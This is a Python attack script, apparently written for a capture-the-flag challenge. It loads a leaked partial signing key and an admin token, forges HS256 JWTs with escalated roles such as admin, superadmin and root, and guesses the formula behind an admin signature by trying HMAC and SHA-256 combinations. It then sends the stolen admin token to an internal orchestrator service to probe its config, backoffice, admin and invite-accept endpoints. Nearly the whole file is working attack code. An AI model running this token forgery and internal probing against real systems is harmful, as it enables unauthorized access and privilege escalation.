import sys,time,json,base64,hmac,hashlib
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe
SECRET=open('/home/thinh/ctf/bypassctf/scratch/72/signing_key_partial.txt').read().strip()
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
print("SECRET", SECRET, "len", len(SECRET))
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def mk(kid, role, key_bytes, email="agent72@example.com", extra=None):
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":kid},separators=(',',':')).encode())
    p={"email":email,"role":role,"exp":int(time.time())+3600}
    if extra: p.update(extra)
    pb=b64u(json.dumps(p,separators=(',',':')).encode())
    sig=b64u(hmac.new(key_bytes, f"{h}.{pb}".encode(), hashlib.sha256).digest())
    return f"{h}.{pb}.{sig}"
print("== key form tests (role=operator, kid=default) ==")
for name,kb in [("utf8str",SECRET.encode()),("hexbytes",bytes.fromhex(SECRET))]:
    st,b=probe("http://orchestrator:9000/health", mk("default","operator",kb))
    print(name, "->", st, b[:100]); time.sleep(0.5)
print("== role tests with valid key ==")
kb = SECRET.encode()
for role in ["operator","admin","viewer","staff","backoffice","superadmin","root"]:
    st,b=probe("http://orchestrator:9000/health", mk("default",role,kb))
    print(role, "->", st, b[:100]); time.sleep(0.5)
print("== adm_sig formula guesses ==")
sig="314cb24d84871363865af6232a1ef3c41220095905ccad256e38b36140102989"
email="agent72@example.com"; role="admin"; scope="backoffice"
derived="6dc2aeaad03c5734b1fcd70728a68c120a2c1d3a5b14dfba5714be325434fb79"
msgs=[email, f"{email}:{role}", f"{email}:{scope}", f"{email}:{role}:{scope}", f"{role}:{email}:{scope}", f"{role}:{scope}:{email}", json.dumps({"email":email,"role":role,"scope":scope},sort_keys=True,separators=(',',':')), f"{email}|{role}|{scope}"]
keys={"def_str":SECRET.encode(),"def_hex":bytes.fromhex(SECRET),"derived_str":derived.encode(),"derived_hex":bytes.fromhex(derived)}
for kn,k in keys.items():
    for m in msgs:
        if hmac.new(k,m.encode(),hashlib.sha256).hexdigest()==sig: print("HMAC MATCH",kn,repr(m))
        if hashlib.sha256(k+m.encode()).hexdigest()==sig: print("SHA k+m",kn,repr(m))
        if hashlib.sha256(m.encode()+k).hexdigest()==sig: print("SHA m+k",kn,repr(m))
print("== orchestrator config/health via probe with admin token ==")
for u in ["http://orchestrator:9000/config","http://orchestrator:9000/health","http://orchestrator:9000/","http://orchestrator:9000/assets/app.js.map"]:
    st,b=probe(u, ADMIN)
    print(u, "->", st, b[:400]); time.sleep(0.5)
print("== internal edge via probe (admin token) ==")
for u in ["http://orchestrator:3000/","http://orchestrator:3000/dashboard","http://orchestrator:3000/backoffice","http://orchestrator:3000/room","http://orchestrator:3000/decisions","http://orchestrator:3000/admin","http://orchestrator:3000/api/probe","http://orchestrator:3000/api/invite/accept"]:
    st,b=probe(u, ADMIN)
    print(u, "->", st, b[:180]); time.sleep(0.5)
